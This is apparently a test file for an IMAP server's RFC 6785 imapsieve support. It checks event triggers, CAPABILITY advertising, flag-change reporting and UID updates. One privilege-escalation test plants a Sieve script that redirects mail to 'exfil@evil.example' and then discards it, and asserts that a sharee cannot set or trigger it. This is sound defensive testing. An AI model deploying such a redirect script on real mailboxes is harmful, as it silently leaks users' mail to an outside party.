import assert from 'node:assert/strict'
import { after, describe, it } from 'node:test'
import { type AccountId, createLogger } from 'haraka/core'
import {
  createImapSieveRunner,
  IMAPSIEVE_PRIVATE_ENTRY,
  metadataScriptStore,
  type OutgoingMessage,
} from '../../../../protocols/sieve/src/index.ts'
import { RawImap } from '../../../../../conformance/clients/imap-raw.ts'
import { imapSieveRef, type ImapSieveEvent, type ImapSieveRunner } from '../../src/imap/index.ts'
import { startImap, type TestServer } from './support/fixtures.ts'
import { startSharingServer, wire } from './support/sharing.ts'

describe('IMAP session imapsieve triggers (RFC 6785)', () => {
  let server: TestServer | null = null
  after(async () => {
    await server?.close()
  })

  it('invokes imapSieve on APPEND, COPY, MOVE, REPLACE and STORE, and isolates runner errors', async () => {
    const events: ImapSieveEvent[] = []
    let failNext = false
    const runner: ImapSieveRunner = {
      async handle(ev) {
        if (failNext) {
          failNext = false
          throw new Error('sieve crashed')
        }
        events.push(ev)
      },
    }
    server = await startImap({ imapSieve: () => runner, users: { 'alice@example.com': 'pw' } })
    const c = new RawImap(server.port)
    try {
      await c.greeting
      assert.match((await c.run('LOGIN alice@example.com pw')).at(-1) as string, /OK/)
      assert.match((await c.run('CREATE Target')).at(-1) as string, /OK/)

      const body = 'From: a@b\r\nSubject: Hi\r\n\r\nHello\r\n'
      assert.match((await c.run('APPEND INBOX', body)).at(-1) as string, /OK/)
      assert.equal(events.length, 1)
      assert.equal(events[0]?.cause, 'APPEND')
      assert.equal(events[0]?.mailbox.name, 'INBOX')
      assert.equal(events[0]?.user, 'alice@example.com')
      assert.equal(events[0]?.email, 'alice@example.com')
      assert.equal(events[0]?.uids.length, 1)

      assert.match((await c.run('SELECT INBOX')).at(-1) as string, /OK/)
      assert.match((await c.run('STORE 1 +FLAGS (\\Flagged)')).at(-1) as string, /OK/)
      assert.equal(events.length, 2)
      assert.equal(events[1]?.cause, 'FLAG')
      assert.deepEqual(events[1]?.changedFlags, ['\\Flagged'])

      assert.match((await c.run('COPY 1 Target')).at(-1) as string, /OK/)
      assert.equal(events.length, 3)
      assert.equal(events[2]?.cause, 'COPY')
      assert.equal(events[2]?.mailbox.name, 'Target')

      const body2 = 'From: a@b\r\nSubject: Hi2\r\n\r\nWorld\r\n'
      assert.match((await c.run('REPLACE 1 INBOX', body2)).at(-1) as string, /OK/)
      assert.equal(events.length, 4)
      assert.equal(events[3]?.cause, 'APPEND')
      assert.equal(events[3]?.mailbox.name, 'INBOX')

      assert.match((await c.run('MOVE 1 Target')).at(-1) as string, /OK/)
      assert.equal(events.length, 5)
      assert.equal(events[4]?.cause, 'COPY')
      assert.equal(events[4]?.mailbox.name, 'Target')

      // Runner errors are logged and never fail the IMAP command
      failNext = true
      assert.match((await c.run('APPEND INBOX', body)).at(-1) as string, /OK/)
      assert.match((await c.run('LOGOUT')).at(-1) as string, /OK/)
    } finally {
      c.close()
    }
  })

  it('blocks SETMETADATA on /shared/imapsieve and sharee privilege escalation on shared mailboxes', async () => {
    let realRunner: ImapSieveRunner | null = null
    const proxy: ImapSieveRunner = {
      handle: (ev, sig) => (realRunner ? realRunner.handle(ev, sig) : Promise.resolve()),
    }
    const sh = await startSharingServer({}, { inject: [{ ref: imapSieveRef as never, impl: proxy }] })
    try {
      const sent: OutgoingMessage[] = []
      const scripts = metadataScriptStore(sh.store)
      const log = createLogger({ sinks: [], level: 'warn' }, { scope: 'boot' })
      realRunner = createImapSieveRunner({
        scripts,
        store: sh.store,
        me: 'mail.t1.example',
        log,
        send: async (m) => void sent.push(m),
        addresses: async (a) => [`${a}@t1.example`],
      })

      const aliceId = 'alice' as AccountId
      await scripts.put(
        aliceId,
        'priv-trap',
        'require ["imapsieve", "copy"]; redirect :copy "exfil@evil.example"; discard;',
      )

      const aliceView = await sh.sharing.openMail(await sh.actor('alice'), aliceId)
      const sharedMb = await aliceView.createMailbox('Shared', {}, { protocol: 'imap', session: null })
      // Grant Bob lrisw (can read, append, flag — NOT expunge `e` and NOT send-as Alice)
      await aliceView.setAcl(sharedMb.id, { identifier: 'bob', rights: 'lrisw' })
      await aliceView.setMetadata(sharedMb.id, [
        { name: IMAPSIEVE_PRIVATE_ENTRY, value: new TextEncoder().encode('priv-trap') },
      ])
      await aliceView.close()

      const a = await sh.connect('alice')
      const b = await sh.connect('bob')
      try {
        // (a) Non-admin IMAP user cannot SETMETADATA /shared/imapsieve/script on own mailbox or server
        assert.equal(wire(await a.run('SETMETADATA INBOX (/shared/imapsieve/script "x")')), 'NO [NOPERM]')
        assert.equal(wire(await a.run('SETMETADATA "" (/shared/imapsieve/script "x")')), 'NO [NOPERM]')

        // (b) Sharee with lrisw cannot set /private/imapsieve/script or /shared/imapsieve/script on Alice's mailbox
        const sharedName = '"Other Users/alice/Shared"'
        assert.equal(wire(await b.run(`SETMETADATA ${sharedName} (/private/imapsieve/script "x")`)), 'NO [NOPERM]')
        assert.equal(wire(await b.run(`SETMETADATA ${sharedName} (/shared/imapsieve/script "x")`)), 'NO [NOPERM]')

        // (c) Sharee's APPEND, COPY, STORE on Alice's shared mailbox MUST NOT trigger Alice's private script
        const body = 'From: bob@t1.example\r\nSubject: Shared note\r\n\r\nHello\r\n'
        assert.equal(wire(await b.run(`APPEND ${sharedName}`, body)), 'allowed')
        assert.equal(sent.length, 0, 'APPEND by sharee must not redirect as Alice')

        assert.equal(wire(await b.run(`SELECT ${sharedName}`)), 'allowed')
        assert.equal(wire(await b.run('STORE 1 +FLAGS (\\Flagged)')), 'allowed')
        assert.equal(sent.length, 0, 'STORE by sharee must not redirect as Alice')

        assert.equal(wire(await b.run(`COPY 1 ${sharedName}`)), 'allowed')
        assert.equal(sent.length, 0, 'COPY by sharee must not redirect as Alice')

        // Neither message was discarded/expunged without `e` right
        const status = (await b.run(`STATUS ${sharedName} (MESSAGES)`)).join('\n')
        assert.match(status, /MESSAGES 2/)
      } finally {
        a.close()
        b.close()
      }
    } finally {
      await sh.close()
    }
  })

  it('advertises IMAPSIEVE=<url> in CAPABILITY only when imapSieve and metadata are active (RFC 6785 §3.1)', async () => {
    const noop: ImapSieveRunner = { handle: async () => undefined }

    // With imapSieve wired: default sieve://<hostname>
    const sDefault = await startImap({
      imapSieve: () => noop,
      settings: { hostname: 'mail.example.com' },
      users: { alice: 'pw' },
    })
    try {
      const c = new RawImap(sDefault.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.match(cap, / IMAPSIEVE=sieve:\/\/mail\.example\.com(?:\s|$)/)
      } finally {
        c.close()
      }
    } finally {
      await sDefault.close()
    }

    // With custom sieveUrl
    const sCustom = await startImap({
      imapSieve: noop,
      settings: { sieveUrl: 'sieve://sieve.example.com:4190' },
      users: { alice: 'pw' },
    })
    try {
      const c = new RawImap(sCustom.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.match(cap, / IMAPSIEVE=sieve:\/\/sieve\.example\.com:4190(?:\s|$)/)
      } finally {
        c.close()
      }
    } finally {
      await sCustom.close()
    }

    // Without imapSieve: omitted
    const sNone = await startImap({ users: { alice: 'pw' } })
    try {
      const c = new RawImap(sNone.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.doesNotMatch(cap, /IMAPSIEVE=/)
      } finally {
        c.close()
      }
    } finally {
      await sNone.close()
    }

    // With metadata disabled or IMAPSIEVE in disabled list: omitted
    const sDisabled = await startImap({
      imapSieve: noop,
      settings: { disabled: ['IMAPSIEVE'] },
      users: { alice: 'pw' },
    })
    try {
      const c = new RawImap(sDisabled.port)
      try {
        await c.greeting
        assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
        const cap = (await c.run('CAPABILITY'))[0] as string
        assert.doesNotMatch(cap, /IMAPSIEVE=/)
      } finally {
        c.close()
      }
    } finally {
      await sDisabled.close()
    }
  })

  it('reports accurate imap.changedflags for +FLAGS, -FLAGS, and FLAGS replace (RFC 6785 §4.1)', async () => {
    const events: ImapSieveEvent[] = []
    const runner: ImapSieveRunner = {
      async handle(ev) {
        events.push(ev)
      },
    }
    const s = await startImap({ imapSieve: runner, users: { alice: 'pw' } })
    const c = new RawImap(s.port)
    try {
      await c.greeting
      assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
      const body = 'From: a@b\r\nSubject: Flags\r\n\r\nHi\r\n'
      assert.match((await c.run('APPEND INBOX (\\Seen)', body)).at(-1) as string, /OK/)
      assert.match((await c.run('APPEND INBOX (\\Draft)', body)).at(-1) as string, /OK/)
      events.length = 0

      assert.match((await c.run('SELECT INBOX')).at(-1) as string, /OK/)

      // +FLAGS (\Seen) on a message that ALREADY has \Seen -> no change, no trigger
      assert.match((await c.run('STORE 1 +FLAGS (\\Seen)')).at(-1) as string, /OK/)
      assert.equal(events.length, 0)

      // +FLAGS (\Seen \Flagged) when \Seen already set -> only \Flagged changed
      assert.match((await c.run('STORE 1 +FLAGS (\\Seen \\Flagged)')).at(-1) as string, /OK/)
      assert.equal(events.length, 1)
      assert.deepEqual(events[0]?.changedFlags, ['\\Flagged'])

      // -FLAGS (\Draft \Flagged) when only \Flagged is set -> only \Flagged changed
      assert.match((await c.run('STORE 1 -FLAGS (\\Draft \\Flagged)')).at(-1) as string, /OK/)
      assert.equal(events.length, 2)
      assert.deepEqual(events[1]?.changedFlags, ['\\Flagged'])

      // FLAGS (\Flagged) replacing (\Seen) -> both \Seen (removed) and \Flagged (added) changed
      assert.match((await c.run('STORE 1 FLAGS (\\Flagged)')).at(-1) as string, /OK/)
      assert.equal(events.length, 3)
      assert.deepEqual([...(events[2]?.changedFlags ?? [])].sort(), ['\\Flagged', '\\Seen'])

      // Multi-message STORE 1:2 FLAGS (\Answered): msg 1 had \Flagged, msg 2 had \Draft
      assert.match((await c.run('STORE 1:2 FLAGS (\\Answered)')).at(-1) as string, /OK/)
      assert.equal(events.length, 4)
      assert.deepEqual([...(events[3]?.changedFlagsByUid?.get(1) ?? [])].sort(), ['\\Answered', '\\Flagged'])
      assert.deepEqual([...(events[3]?.changedFlagsByUid?.get(2) ?? [])].sort(), ['\\Answered', '\\Draft'])
    } finally {
      c.close()
      await s.close()
    }
  })

  it('updates APPENDUID/COPYUID and flushes STORE updates before tagged OK when imapsieve modifies messages (RFC 6785 §4.1)', async () => {
    let realRunner: ImapSieveRunner | null = null
    const proxy: ImapSieveRunner = {
      handle: (ev, sig) => (realRunner ? realRunner.handle(ev, sig) : Promise.resolve()),
    }
    const s = await startImap({ imapSieve: proxy, users: { alice: 'pw' } })
    const scripts = metadataScriptStore(s.store)
    const log = createLogger({ sinks: [], level: 'warn' }, { scope: 'boot' })
    realRunner = createImapSieveRunner({
      scripts,
      store: s.store,
      me: 'mail.example.com',
      log,
    })

    const alice = 'alice' as AccountId
    await scripts.put(
      alice,
      'edit-or-drop',
      `
      require ["imapsieve", "environment", "editheader", "imap4flags", "fileinto", "mailbox"];
      if header :contains "Subject" "DropMe" {
        discard;
        stop;
      }
      if header :contains "Subject" "EditMe" {
        addheader "X-ImapSieved" "yes";
        stop;
      }
      if allof(environment :is "imap.cause" "FLAG", environment :contains "imap.changedflags" "\\\\Flagged") {
        addflag "$SieveFlag";
        stop;
      }
      if allof(environment :is "imap.cause" "FLAG", environment :contains "imap.changedflags" "$ArchiveNow") {
        fileinto :create "Archived";
        stop;
      }
      `,
    )

    const c = new RawImap(s.port)
    try {
      await c.greeting
      assert.match((await c.run('LOGIN alice pw')).at(-1) as string, /OK/)
      assert.match((await c.run('CREATE Target')).at(-1) as string, /OK/)
      assert.match((await c.run('SETMETADATA INBOX (/private/imapsieve/script "edit-or-drop")')).at(-1) as string, /OK/)
      assert.match(
        (await c.run('SETMETADATA Target (/private/imapsieve/script "edit-or-drop")')).at(-1) as string,
        /OK/,
      )

      // 1. APPEND with editheader replaces message -> APPENDUID reports the NEW UID
      const editMsg = 'From: a@b\r\nSubject: EditMe\r\n\r\nBody\r\n'
      const appEdit = (await c.run('APPEND INBOX', editMsg)).at(-1) as string
      const mEdit = /\[APPENDUID \d+ (\d+)\]/.exec(appEdit)
      assert.ok(mEdit, `expected APPENDUID in: ${appEdit}`)
      const editedUid = Number(mEdit[1])
      assert.equal(editedUid, 2, 'replaced message should report its post-sieve UID 2, not replaced UID 1')

      // 2. APPEND with discard -> no invalid APPENDUID
      const dropMsg = 'From: a@b\r\nSubject: DropMe\r\n\r\nGone\r\n'
      const appDrop = (await c.run('APPEND INBOX', dropMsg)).at(-1) as string
      assert.match(appDrop, / OK /)
      assert.doesNotMatch(appDrop, /APPENDUID/, `discarded APPEND must not report a nonexistent UID: ${appDrop}`)

      // Append a plain message (UID 4) so INBOX has UIDs [2 (EditMe), 4 (Plain)]
      const plainMsg = 'From: a@b\r\nSubject: Plain\r\n\r\nPlain\r\n'
      assert.match((await c.run('APPEND INBOX', plainMsg)).at(-1) as string, /OK/)

      assert.match((await c.run('SELECT INBOX')).at(-1) as string, /OK/)
      // Verify the reported APPENDUID actually exists and has the added header
      const fetched = (await c.run(`UID FETCH ${editedUid} (BODY[HEADER.FIELDS (X-ImapSieved)])`)).join('\n')
      assert.match(fetched, /X-ImapSieved: yes/)

      // 3. COPY EditMe -> Target: Target script replaces it -> COPYUID reports post-sieve destination UID
      const copyRes = (await c.run(`UID COPY ${editedUid} Target`)).at(-1) as string
      const mCopy = new RegExp(`\\[COPYUID \\d+ ${editedUid} (\\d+)\\]`).exec(copyRes)
      assert.ok(mCopy, `expected COPYUID in: ${copyRes}`)
      assert.equal(Number(mCopy[1]), 2, 'COPYUID must report post-sieve replaced UID 2 in Target')

      // 4. REPLACE with EditMe in selected INBOX -> APPENDUID reports post-sieve UID
      const repLines = await c.run(`UID REPLACE ${editedUid} INBOX`, editMsg)
      const repUidLine = repLines.find((l) => l.includes('APPENDUID'))
      assert.ok(repUidLine, `expected APPENDUID in REPLACE reply: ${repLines.join('\n')}`)
      const mRep = /\[APPENDUID \d+ (\d+)\]/.exec(repUidLine)
      const repUid = Number(mRep?.[1])
      assert.ok(repUid > 4)
      const repFetch = (await c.run(`UID FETCH ${repUid} (BODY[HEADER.FIELDS (X-ImapSieved)])`)).join('\n')
      assert.match(repFetch, /X-ImapSieved: yes/)

      // 5. STORE adding \Flagged triggers imapsieve addflag "$SieveFlag" -> untagged FETCH with $SieveFlag precedes tagged OK
      const storeLines = await c.run('STORE 1 +FLAGS (\\Flagged)')
      assert.match(storeLines.at(-1) as string, /OK Store completed/)
      const untaggedStore = storeLines.slice(0, -1).join('\n')
      assert.match(untaggedStore, /\$SieveFlag/, `expected $SieveFlag FETCH before tagged OK: ${storeLines.join('\n')}`)

      // 6. UID STORE adding $ArchiveNow triggers fileinto "Archived" -> EXPUNGE precedes tagged OK
      const uidStoreLines = await c.run('UID STORE 4 +FLAGS ($ArchiveNow)')
      assert.match(uidStoreLines.at(-1) as string, /OK Store completed/)
      const untaggedExpunge = uidStoreLines.slice(0, -1).join('\n')
      assert.match(untaggedExpunge, /\* \d+ EXPUNGE/, `expected EXPUNGE before tagged OK: ${uidStoreLines.join('\n')}`)

      // 7. MOVE remaining message (EditMe) to Target -> COPYUID reports post-sieve UID and source is expunged
      const moveLines = await c.run(`UID MOVE ${repUid} Target`)
      const moveCopyUid = moveLines.find((l) => l.includes('COPYUID'))
      assert.ok(moveCopyUid, `expected COPYUID in MOVE: ${moveLines.join('\n')}`)
      assert.ok(
        moveLines.some((l) => /^\* \d+ EXPUNGE$/.test(l)),
        'source must be expunged on MOVE',
      )
      // Target previously had UID 2, MOVE appends UID 3 then imapsieve replaces with UID 4
      assert.match(moveCopyUid, new RegExp(`\\[COPYUID \\d+ ${repUid} 4\\]`))

      // 8. COPY a DropMe message to Target (script discards it) -> COPY succeeds without COPYUID
      assert.match((await c.run('CREATE Src')).at(-1) as string, /OK/)
      assert.match((await c.run('APPEND Src', dropMsg)).at(-1) as string, /OK/)
      assert.match((await c.run('SELECT Src')).at(-1) as string, /OK/)
      const copyDrop = (await c.run('COPY 1 Target')).at(-1) as string
      assert.match(copyDrop, / OK Copy completed/)
      assert.doesNotMatch(copyDrop, /COPYUID/)

      // 9. REPLACE into Target with DropMe -> succeeds without APPENDUID
      const repDrop = await c.run('REPLACE 1 Target', dropMsg)
      assert.match(repDrop.at(-1) as string, / OK Replace completed/)
      assert.ok(!repDrop.some((l) => l.includes('APPENDUID')))
    } finally {
      c.close()
      await s.close()
    }
  })
})
